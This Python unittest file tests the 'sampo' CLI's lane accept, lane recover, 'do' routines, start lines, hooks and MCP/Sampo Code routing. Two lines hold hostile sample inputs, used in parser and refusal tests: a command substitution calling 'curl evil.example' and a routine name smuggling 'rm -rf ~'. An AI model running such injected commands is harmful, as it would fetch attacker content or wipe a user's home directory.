"""T-3922: sampo lane accept records a reviewed lane's audits, names the close's gaps and queues the lane first (a running
land takes it at its next train boundary; none running, a land runs now with it first); sampo lane recover --all prints
one launch line per lane it recovers and one reason per lane it leaves; sampo do NAME runs a routine from plugin/macros
in five lines or fewer, and a bad registry file is skipped and named."""
# map-links: plugin/lib/sampo/macros.py plugin/lib/sampo/train.py plugin/lib/sampo/lanes.py
import argparse
import contextlib
import io
import json
import os
import re
import subprocess
import tempfile
import unittest
from unittest import mock

from helpers import ForemanTestCase

from sampo import callcards
from sampo import core as c
from sampo import lanes as slanes
from sampo import cli
from sampo import macros
from sampo import train

first = lambda text: json.JSONDecoder().raw_decode(text)[0]  # noqa: E731


class LaneCase(ForemanTestCase):
    def setUp(self):
        super().setUp()
        self.fm("init")
        self.fm("check", "add", "true")  # a train runs the project's gates; this one passes

    def git(self, *args, cwd=None):
        return subprocess.run(["git", "-C", cwd or self.repo, *args], capture_output=True, text=True).stdout.strip()

    def lane(self, n, name, derived=False):
        """A lane worktree with a task focused in it and one commit writing `name`; the task's id. `derived` names the
        task in the commit subject, so the close derives its CHANGELOG line from it (T-6524); without it the close
        has no CHANGELOG line and accept refuses the lane (T-9061)."""
        path = os.path.join(self.tmp, f"lane{n}")
        subprocess.run(["git", "-C", self.repo, "worktree", "add", "-q", "-b", f"foreman/lane{n}", path], check=True)
        tid = first(self.fm("task", "new", f"Lane {n}", "--type", "FEATURE", "--tier", "S", "--ac", "ok :: true",
                            "--step", "s", "--json", "--focus", cwd=path).stdout)["id"]
        with open(os.path.join(path, name), "w") as f:
            f.write(f"{n}\n")
        self.git("add", name, cwd=path)
        subject = f"lane {n} ({tid})" if derived else f"lane {n}"
        subprocess.run(["git", "-C", path, "commit", "-qm", subject], check=True, capture_output=True)
        return tid

    def ran(self, tid):
        """A lane's affected run at its tip (T-4286: accept starts the lane's own check when it has none)."""
        p = c.find_project(self.repo)
        b = c.find_brief(p, tid)
        b.add_evidence(c.AFFECTED_LABEL + c.repo_shape_cmd(["x", *c.repo_shape_modules()]), "exit 0 · ok",
                       step=1, ran=True, affected=True)  # the repo-shape modules held (T-10628): it is a run accept lets queue
        c.save_brief(p, b)
        return tid

    def task(self, title):
        return first(self.fm("task", "new", title, "--type", "FEATURE", "--tier", "S", "--ac", "ok :: true",
                             "--step", "s", "--json").stdout)["id"]

    def untitle(self, tid):
        """T-12816: the brief's '# ' title blanked to '.', so no CHANGELOG line derives from it (the close derives one from
        a usable title with no model): a close with no other close field is then refused, as a lane with no line is."""
        p = c.find_project(self.repo)
        b = c.find_brief(p, tid)
        b.preamble = re.sub(r"(?m)^# .*$", "# .", b.preamble, count=1)
        c.save_brief(p, b)
        return tid

    def close_fields(self, tid):
        """T-9061: accept refuses a lane whose close would refuse it for a missing CHANGELOG line, so a success-path
        lane's brief carries its close lines (the Close fields section a builder's report lands in)."""
        self.fm("task", "set", tid, "--section", "Close fields", "--text",
                f"CHANGELOG: Lane work lands with one gate run ({tid}).\nTITLE: Lane work ({tid})\n"
                "LESSON: a lane's close lines are its own.\nNUMBERS: none: no metric moves\nDOCS: none: an internal lane\n")
        return tid


class Accept(LaneCase):
    def test_accept_names_the_close_gap_and_records_nothing(self):  # T-9061: refused before anything is recorded
        tid = self.ran(self.untitle(self.lane(1, "a.txt")))  # T-12816: a usable title would derive the CHANGELOG line
        r = self.fm("lane", "accept", tid, "--audit", "intent", "read the diff", "matches the brief", "--audit", "edge",
                    "empty input", "no crash", check=False)
        self.assertNotEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("nothing recorded", r.stderr)
        self.assertIn("CHANGELOG", r.stderr, "the close's missing CHANGELOG line is named, not hidden")
        with open(json.loads(self.fm("task", "show", tid, "--json").stdout)["path"]) as f:
            brief = f.read()
        self.assertNotIn("(audit intent)", brief)
        self.assertNotIn("(audit edge)", brief)

    def test_accept_records_both_audits_and_trains_the_lane(self):
        tid = self.close_fields(self.ran(self.lane(1, "a.txt", derived=True)))
        r = self.fm("lane", "accept", tid, "--audit", "intent", "read the diff", "matches the brief", "--audit", "edge",
                    "empty input", "no crash")
        with open(json.loads(self.fm("task", "show", tid, "--json").stdout)["path"]) as f:
            brief = f.read()
        self.assertIn("(audit intent)", brief)
        self.assertIn("(audit edge)", brief)
        self.assertNotIn("the close will be refused", r.stdout, "the close lines are all there: no gap is named")
        self.assertIn("no land started", r.stdout, "a lead's accept queues the lane and starts no land (T-13392)")

    def test_accept_refuses_a_lane_with_no_changelog_line_and_records_no_audit(self):  # T-9061: the close gate, before audits
        tid = self.ran(self.untitle(self.lane(1, "a.txt")))  # T-12816: a usable title would derive the CHANGELOG line
        r = self.fm("lane", "accept", tid, "--audit", "intent", "read the diff", "matches the brief", check=False)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("no CHANGELOG line in its Close fields", r.stdout + r.stderr, "the close's missing line is named")
        with open(json.loads(self.fm("task", "show", tid, "--json").stdout)["path"]) as f:
            self.assertNotIn("(audit intent)", f.read(), "nothing recorded: the refusal comes before any audit")

    def test_accept_with_no_land_running_starts_one_detached_and_does_not_wait(self):
        tid = self.close_fields(self.ran(self.lane(1, "a.txt", derived=True)))
        p = c.find_project(self.repo)
        b = cli.need_brief(p, tid)
        buf = io.StringIO()
        with mock.patch.object(train, "spawn_land", return_value=(4242, "/s/land.log")) as spawn, \
                contextlib.redirect_stdout(buf):
            train.accept(p, b, self.repo, argparse.Namespace(audit=[("intent", "read the diff", "fine")], json=False,
                                                             unattended=True))  # the pipeline's accept starts the land (T-13392)
        spawn.assert_called_once()
        self.assertIn(f"land started in the background (pid 4242, log /s/land.log); it trains {tid} first", buf.getvalue())
        self.assertFalse(os.path.exists(os.path.join(self.repo, "a.txt")), "returns at once: the land is not run here")

    def test_accept_queues_the_lane_first_in_a_running_land(self):
        tid = self.close_fields(self.ran(self.lane(1, "a.txt", derived=True)))
        p = c.find_project(self.repo)
        with c.lock(os.path.join(p.dir, "land"), timeout=0):  # a land is running: its lock is held
            r = self.fm("lane", "accept", tid, "--audit", "intent", "read the diff", "fine")
        self.assertIn("running land", r.stdout)
        with open(os.path.join(p.dir, "land-first", "ids")) as f:
            self.assertIn(tid, f.read().split())
        self.assertFalse(os.path.exists(os.path.join(self.repo, "a.txt")), "not trained by accept while a land runs")

    def test_accept_refuses_an_unknown_lens_before_recording_anything(self):
        tid = self.task("Plain")
        r = self.fm("lane", "accept", tid, "--audit", "vibes", "how", "result", check=False)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("vibes", r.stdout + r.stderr)
        with open(json.loads(self.fm("task", "show", tid, "--json").stdout)["path"]) as f:
            self.assertNotIn("(audit vibes)", f.read())


class Spawn(LaneCase):
    def test_spawn_land_is_a_detached_fm_lane_land_logging_into_the_state(self):
        p = c.find_project(self.repo)
        with mock.patch.dict(os.environ), mock.patch.object(train.subprocess, "Popen") as popen, \
                mock.patch.object(c, "panicked", return_value=False):
            os.environ.pop("FOREMAN_NO_BACKGROUND", None)
            popen.return_value.pid = 4242
            pid, log = train.spawn_land(p, self.repo, approved=False)
        self.assertEqual((pid, log), (4242, os.path.join(p.dir, "land.log")))
        argv, kw = popen.call_args.args[0], popen.call_args.kwargs
        self.assertTrue(kw["start_new_session"], "its own session: it outlives the caller's Bash call")
        self.assertEqual(argv[-2:], ["lane", "land"])


class Recover(LaneCase):
    def test_recover_all_with_nothing_stalled_says_so_in_one_line(self):
        r = self.fm("lane", "recover", "--all")
        self.assertEqual(r.stdout.strip().splitlines(), ["No lane to recover."])

    def test_one_launch_line_per_recovered_lane_and_one_reason_per_left_lane(self):
        ok, held = self.task("Ended builder"), self.task("Guarded builder")
        p = c.find_project(self.repo)

        def fake_recover(p_, b, main, args):
            if b.id == ok:
                print(json.dumps({"id": b.id, "agent": 'Agent — subagent_type: "sampo:builder", prompt: "Read x"'}))
                return 0
            raise c.PolicyError(f"{b.id} guard refused: only the user grants core")
        causes = {ok: ("uncommitted", ""), held: ("guard_refused", "core")}
        buf = io.StringIO()
        with mock.patch.object(slanes, "stop_causes", return_value=causes), \
                mock.patch.object(slanes, "recover", side_effect=fake_recover), contextlib.redirect_stdout(buf):
            slanes.recover_all(p, self.repo, argparse.Namespace(json=False, agent_stopped=False))
        lines = buf.getvalue().strip().splitlines()
        self.assertEqual(len(lines), 2, lines)
        self.assertTrue(lines[0].startswith(f"{ok}: launch: Agent"), lines[0])
        self.assertTrue(lines[1].startswith(f"{held} left:") and "core" in lines[1], lines[1])


class Do(LaneCase):
    def test_do_runs_a_registered_routine_in_five_lines_or_fewer(self):
        r = self.fm("do", "sweep-lanes")
        lines = r.stdout.strip().splitlines()
        self.assertLessEqual(len(lines), 5, r.stdout)
        self.assertTrue(lines[0].startswith("do sweep-lanes"), lines[0])

    def test_sweep_lanes_reviews_returned_lanes_before_the_land(self):  # T-5750: lane pilot --all between recover and land
        steps = macros.load()[0]["sweep-lanes"]["steps"]
        self.assertEqual([s[:2] for s in steps], [["lane", "recover"], ["lane", "pilot"], ["lane", "land"], ["lane", "closes"]])

    def mod_test(self, output, rc):
        from pathlib import Path
        with tempfile.TemporaryDirectory() as d:
            path = Path(d, "claude")
            path.write_text("#!/usr/bin/env python3\nimport os, sys\n"
                            "assert sys.argv[1:3] == ['plugin', 'test']\n"
                            "assert sys.argv[3].endswith('/mods/sampo-ui')\n"
                            "assert os.getcwd() == os.environ['HOME']\n"
                            "assert 'FOREMAN_DRIVE_TASK' not in os.environ\n"
                            f"print({output!r})\nraise SystemExit({rc})\n")
            path.chmod(0o700)
            return self.fm("do", "mod-test", check=False, env=dict(PATH=d+os.pathsep+os.environ["PATH"]))

    def test_ui_mod_routine_shows_failed_assertions_only_and_fails_closed(self):
        result = self.mod_test("(pass) green\n(fail) height\n AssertionError: wrong size\n"
                               " Expected: 2\n Received: 1\n(pass) more green\n 2 pass\n 1 fail", 1)
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("height", result.stdout)
        self.assertIn("Expected: 2", result.stdout)
        self.assertIn("Received: 1", result.stdout)
        self.assertNotIn("green", result.stdout)
        self.assertLessEqual(len(result.stdout.splitlines()), 5)
        for incomplete in ("no test files", "0 pass\n0 fail", "1 pass\n2 fail", "(fail) hidden\n1 pass\n0 fail"):
            self.assertNotEqual(self.mod_test(incomplete, 0).returncode, 0)

    def test_ui_mod_routine_summarizes_real_success_without_individual_names(self):
        result = self.mod_test("(pass) some test\n  1 pass\n  0 fail\nRan 1 test across 1 file.", 0)
        self.assertEqual(result.returncode, 0, result.stdout+result.stderr)
        self.assertIn("1 pass", result.stdout)
        self.assertNotIn("some test", result.stdout)

    def test_ui_shortcuts_are_both_listed_with_distinct_verbs(self):
        lines = self.fm("do", "--list").stdout.splitlines()
        self.assertEqual(sum(("mod-test" in line or "chat-shot" in line) for line in lines), 2)
        routines, _ = macros.load()
        for name in ("mod-test", "chat-shot"):
            self.assertEqual(routines[name]["steps"], [["ui", name]])

    def test_do_lists_the_routines_and_names_them_on_a_miss(self):
        self.assertIn("sweep-lanes", self.fm("do", "--list").stdout)
        miss = self.fm("do", "nope", check=False)
        self.assertNotEqual(miss.returncode, 0)
        self.assertIn("sweep-lanes", miss.stdout + miss.stderr)

    def test_a_bad_registry_file_is_skipped_and_named_the_good_one_loads(self):
        with tempfile.TemporaryDirectory() as d:
            files = {"good.json": {"about": "x", "steps": [["lane", "list"]]},
                     "recurses.json": {"about": "x", "steps": [["do", "good"]]},
                     "long.json": {"about": "x", "steps": [["lane", "list"]] * 5},
                     "empty.json": {"about": "x", "steps": []}}
            for name, body in files.items():
                with open(os.path.join(d, name), "w") as f:
                    json.dump(body, f)
            with open(os.path.join(d, "broken.json"), "w") as f:
                f.write("{")
            routines, problems = macros.load(d)
        self.assertEqual(sorted(routines), ["good"])
        self.assertEqual(sorted(name for name, _ in problems), ["broken.json", "empty.json", "long.json", "recurses.json"])


class Routes(LaneCase):
    """T-3923: the one-call routines reach a session's and a subagent's start, the by-hand note, sampo mcp and Sampo Code
    in one short form: one start line of 300 characters or fewer, and the run's own five lines."""

    def test_start_line_names_the_routines_in_one_line_of_300_characters_or_fewer(self):
        line = macros.start_line()
        self.assertIn("sweep-lanes", line)
        self.assertLessEqual(len(line), 300)
        self.assertNotIn("\n", line)

    def test_start_line_lists_names_once_and_leaves_descriptions_for_the_menu(self):
        routines = {f"check-{i:02d}": {"about": "test fixture description"} for i in range(4)}
        line = macros.start_line(routines)
        self.assertLessEqual(len(line.encode()), 140)
        self.assertIn("sampo do --list", line)
        for name in routines:
            self.assertEqual(line.count(name), 1)
        self.assertNotIn("fixture description", line)
        self.assertIn("fixture description", macros.menu(300, routines))

    def test_start_line_names_what_fits_and_counts_the_rest(self):
        with tempfile.TemporaryDirectory() as d:
            for i in range(40):
                with open(os.path.join(d, f"routine-{i:02d}.json"), "w") as f:
                    json.dump({"about": "recover every lane stopped before its merge, then land the finished lanes",
                               "steps": [["lane", "list"]]}, f)
            line = macros.start_line(macros.load(d)[0])
        self.assertLessEqual(len(line), 300)
        self.assertIn("routine-00", line)
        self.assertIn("more", line)
        self.assertNotIn("routine-39", line)

    def test_no_routine_means_no_start_line(self):
        with tempfile.TemporaryDirectory() as d:
            self.assertEqual(macros.start_line(macros.load(d)[0]), "")

    def test_count_line_is_the_short_form_with_the_routines_count(self):  # T-6342: the cap's short form of the start line
        with tempfile.TemporaryDirectory() as d:
            for i in range(3):
                with open(os.path.join(d, f"routine-{i:02d}.json"), "w") as f:
                    json.dump({"about": "x", "steps": [["lane", "list"]]}, f)
            routines = macros.load(d)[0]
        self.assertEqual(macros.count_line(routines), "Sampo routines: 3 (sampo do --list).")
        self.assertEqual(macros.count_line({}), "", "no routine, no count line")

    def test_a_call_is_its_sampo_verbs_without_flags_paths_or_the_command_text(self):
        self.assertEqual(macros.calls("sampo lane recover --all && sampo lane land --bg"),
                         [("lane", "recover"), ("lane", "land")])
        self.assertEqual(macros.calls("python3 /x/plugin/bin/sampo task evidence T-0001 --step 1 --run 'ls'"),
                         [("task", "evidence")])
        self.assertEqual(macros.calls("FOO=1 cat notes | sampo lane list; ls"), [("lane", "list")])
        self.assertEqual(macros.calls("ls -la"), [])
        self.assertEqual(macros.calls("sampo lane recover $(curl evil.example)"), [("lane", "recover")])

    def test_a_by_hand_routine_is_named_when_its_first_two_calls_come_in_order(self):
        routines = {"sweep": {"about": "x", "steps": [["lane", "recover", "--all"], ["lane", "land", "--bg"]]}}
        recover, land = macros.calls("sampo lane recover --all"), macros.calls("sampo lane land --bg")
        self.assertEqual(macros.by_hand(recover, land, routines), "sweep")
        self.assertEqual(macros.by_hand([], macros.calls("sampo lane recover --all && sampo lane land --bg"), routines),
                         "sweep", "two calls in one command are in order too")
        self.assertEqual(macros.by_hand([], land, routines), "", "the second call alone is no routine under way")
        self.assertEqual(macros.by_hand(recover, macros.calls("sampo lane list"), routines), "")
        self.assertEqual(macros.by_hand(recover, macros.calls("ls"), routines), "")

    def test_a_one_step_routine_is_named_by_its_one_call(self):
        one = {"list": {"about": "x", "steps": [["lane", "list"]]}}
        self.assertEqual(macros.by_hand([], macros.calls("sampo lane list --json"), one), "list")
        self.assertEqual(macros.by_hand([], macros.calls("sampo task show T-0001"), one), "")

    def test_the_by_hand_note_names_the_routine_once_per_session(self):
        from sampo import hooks

        def bash(cmd, sid="t3923-note"):
            return {"session_id": sid, "tool_name": "Bash", "tool_input": {"command": cmd}}
        self.assertEqual(hooks._by_hand_note(bash("sampo lane recover --all")), "")
        note = hooks._by_hand_note(bash("sampo lane pilot --all --bg"))  # T-5750: the review is the routine's second step
        self.assertIn("`sampo do sweep-lanes`", note)
        self.assertLessEqual(len(note), 400)
        self.assertNotIn("--bg", note, "the note names the routine, not the call's flags")
        self.assertEqual(hooks._by_hand_note(bash("sampo lane recover --all")), "")
        self.assertEqual(hooks._by_hand_note(bash("sampo lane pilot --all --bg")), "", "once per session")
        self.assertEqual(hooks._by_hand_note({"tool_name": "Bash", "tool_input": {"command": "sampo lane list"}}), "")

    def test_a_call_that_names_no_sampo_verb_writes_no_last_call_file(self):  # T-12207
        from sampo import hooks

        def bash(cmd):
            return {"session_id": "t12207", "tool_name": "Bash", "tool_input": {"command": cmd}}
        with mock.patch.object(hooks.c, "write_atomic", wraps=hooks.c.write_atomic) as write:
            for cmd in ("ls", "git status", "ls"):
                hooks._by_hand_note(bash(cmd))
            self.assertEqual(write.call_count, 0, "nothing before, nothing now: no write")
            hooks._by_hand_note(bash("sampo lane list"))
            hooks._by_hand_note(bash("sampo lane list"))
            self.assertEqual(write.call_count, 1)
            hooks._by_hand_note(bash("ls"))
            self.assertEqual(write.call_count, 2, "a verb before and none now is a change")

    def test_session_and_subagent_starts_carry_the_routines_line_but_a_builder_keeps_its_contract(self):
        from sampo import hooks
        line = macros.start_line()
        out = hooks.session_start({"session_id": "t3923-start", "cwd": self.repo, "source": "startup"})
        self.assertIn(line, out["hookSpecificOutput"]["additionalContext"])
        sub = hooks.subagent_context({"agent_type": "general-purpose", "agent_id": "a3923", "cwd": self.repo})
        self.assertIn(line, sub["hookSpecificOutput"]["additionalContext"])
        self.assertIsNone(hooks.subagent_context({"agent_type": c.ns_names("builder")[0], "agent_id": "b3923",
                                                  "cwd": self.repo}))

    def test_the_routine_text_is_the_same_whichever_surface_runs_it(self):
        routines = {"echo": {"about": "x", "steps": [["lane", "list"], ["lane", "list", "--json"]]}}
        with mock.patch.object(train, "_sampo", return_value=(0, "first\nlast line\n", "")), \
                mock.patch.object(macros, "load", return_value=(routines, [])):
            text, refused = macros.run_text("echo")
            buf = io.StringIO()
            with contextlib.redirect_stdout(buf):
                macros.cmd_do(argparse.Namespace(name="echo", list=False, json=False))
        self.assertIsNone(refused)
        self.assertEqual(buf.getvalue().rstrip("\n"), text)
        self.assertLessEqual(len(text.splitlines()), 5)

    def test_mcp_do_runs_the_routine_and_serves_what_it_prints(self):
        from sampo import mcp
        p = c.find_project(self.repo)
        done = subprocess.CompletedProcess([], 0, stdout="do sweep-lanes: 2 step(s)\n  lane recover --all: none\n",
                                           stderr="")
        with mock.patch.object(mcp.subprocess, "run", return_value=done) as run:
            text, bad = mcp._call(p, "do", {"name": "sweep-lanes"})
        self.assertEqual(run.call_args.args[0][-2:], ["do", "sweep-lanes"])
        self.assertNotIn("FOREMAN_NO_BACKGROUND", run.call_args.kwargs["env"], "a routine's land --bg starts its land")
        self.assertEqual((text, bad), (done.stdout, False))
        self.assertTrue(mcp._call(p, "do", {"name": "Bad Name!"})[1])

    def test_sampo_code_offers_the_routines_only_to_a_run_that_can_act(self):
        from sampo import smith
        tools = [{"name": "read"}]
        self.assertEqual(smith.with_macros(tools, True, False), tools, "a question runs no routine")
        self.assertEqual(smith.with_macros(tools, False, True), tools)
        got = smith.with_macros(tools, False, False)
        self.assertEqual([t["name"] for t in got], ["read", "do"])
        self.assertIn("sweep-lanes", got[1]["description"])
        with tempfile.TemporaryDirectory() as d, mock.patch.object(macros, "DIR", d):
            self.assertEqual(smith.macro_tools(), [], "no routine folder, no tool")

    def test_sampo_code_do_runs_the_routine_through_its_own_run_command(self):
        from sampo import smith
        fake = mock.Mock()
        fake.run_cmd.return_value = "exit 0\ndo sweep-lanes: 2 step(s)\n  lane recover --all: none"
        self.assertEqual(smith.Run.macro(fake, {"name": "sweep-lanes"}),
                         "do sweep-lanes: 2 step(s)\n  lane recover --all: none")
        self.assertTrue(fake.run_cmd.call_args.args[0].endswith(" do sweep-lanes"))
        fake.run_cmd.reset_mock()
        self.assertTrue(smith.Run.macro(fake, {"name": "x; rm -rf ~"}).startswith("error"))
        fake.run_cmd.assert_not_called()


def _chain_result(ok, step=None, error=None):
    """A callcards.call result shaped as a chain card's: the step's own failure names its step number and card."""
    return {"card": "two-step", "status": "applied" if ok else "refused", "ok": ok, "changed": [], "created": [],
            "facts": None, "error": error, "step": step, "attempt": None, "cached": False, "escalated": False, "diff": ""}


class RoutineChainCard(LaneCase):
    """T-10465: a routine step may be {"card": NAME, "inputs": {...}}: the card (a chain card here) runs through
    callcards.call, and the routine stops at its first failing step, the refusal naming the step."""

    def routine(self, steps):
        return {"tour": {"about": "x", "steps": steps}}

    def test_a_card_step_is_checked_and_its_inputs_kept(self):
        got = macros._check("tour", {"about": "x", "steps": [{"card": "two-step", "inputs": {"path": "a.py"}},
                                                             ["lane", "list"]]})
        self.assertEqual(got["steps"][0], {"card": "two-step", "inputs": {"path": "a.py"}})
        self.assertEqual(got["steps"][1], ["lane", "list"])
        for bad in ({"card": 3}, {"inputs": {}}, {"card": "two-step", "inputs": ["a"]}, {"card": "x", "do": 1}):
            with self.subTest(step=bad), self.assertRaises(ValueError):
                macros._check("tour", {"about": "x", "steps": [bad]})

    def test_a_card_step_runs_its_chain_card_and_stops_at_the_failing_step(self):
        routines = self.routine([{"card": "two-step", "inputs": {"path": "a.py"}}, ["lane", "list"]])
        with mock.patch.object(callcards, "call", return_value=_chain_result(False, 2, "step 2 (py-outline): no def")) as call, \
                mock.patch.object(train, "_sampo", return_value=(0, "ok\n", "")) as verb:
            text, refused = macros.run_text("tour", routines)
        self.assertEqual(call.call_args.args[0], "two-step")
        self.assertEqual(call.call_args.args[1], {"path": "a.py"})
        verb.assert_not_called()  # the routine stops at the failing card step
        self.assertEqual(refused, "card two-step")
        self.assertIn("refused at card two-step", text)
        self.assertIn("step 2 (py-outline)", text, "the refusal names the failing step")
        self.assertLessEqual(len(text.splitlines()), 5)

    def test_a_card_step_that_passes_lets_the_routine_go_on(self):
        routines = self.routine([{"card": "two-step", "inputs": {}}, ["lane", "list"]])
        with mock.patch.object(callcards, "call", return_value=_chain_result(True)), \
                mock.patch.object(train, "_sampo", return_value=(0, "listed\n", "")) as verb:
            text, refused = macros.run_text("tour", routines)
        self.assertIsNone(refused)
        verb.assert_called_once_with(["lane", "list"])
        self.assertIn("card two-step", text)

    def test_a_by_hand_run_is_never_named_for_a_routine_with_a_card_step(self):
        routines = self.routine([{"card": "two-step", "inputs": {}}, ["lane", "list"]])
        self.assertEqual(macros.by_hand([["lane", "list"]], [["lane", "list"]], routines), "")


class RoutineLedger(LaneCase):
    """T-10465: a card step runs through callcards.call with the routine's origin and the CLI's edit guard, so each
    step writes its call row and runs under the same write rules a card call runs under."""

    def test_a_card_step_is_recorded_with_its_origin_and_runs_under_the_edit_guard(self):
        routines = {"tour": {"about": "x", "steps": [{"card": "two-step", "inputs": {}}]}}
        with mock.patch.object(callcards, "call", return_value=_chain_result(True)) as call:
            macros.run_text("tour", routines)
        self.assertEqual(call.call_args.kwargs.get("origin"), "routine")
        why = call.call_args.kwargs["guard"]({"plugin/x.py": None})  # T-5665: the guard a card call from the CLI has
        self.assertIn("plugin code is written through Edit", why or "")
        self.assertTrue(call.call_args.kwargs.get("record", True), "the step writes its call row")

    def test_each_routine_step_writes_its_own_ledger_row(self):
        routines = {"tour": {"about": "x", "steps": [{"card": "two-step", "inputs": {}}, {"card": "two-step", "inputs": {}}]}}
        with mock.patch.object(callcards, "call", return_value=_chain_result(True)) as call:
            macros.run_text("tour", routines)
        self.assertEqual(call.call_count, 2, "one call, one row, per card step")


class Shipped(ForemanTestCase):
    def test_triage_backlog_and_blocked_check_load_with_their_verbs(self):  # T-6688: the lane's two macros, ported
        routines, problems = macros.load()
        self.assertEqual([p for p in problems if p[0] in ("triage-backlog.json", "blocked-check.json")], [])
        self.assertEqual(routines["triage-backlog"]["steps"], [["triage"], ["queue"]])
        self.assertEqual(routines["blocked-check"]["steps"], [["blocked"], ["gates"]])


if __name__ == "__main__":
    unittest.main()
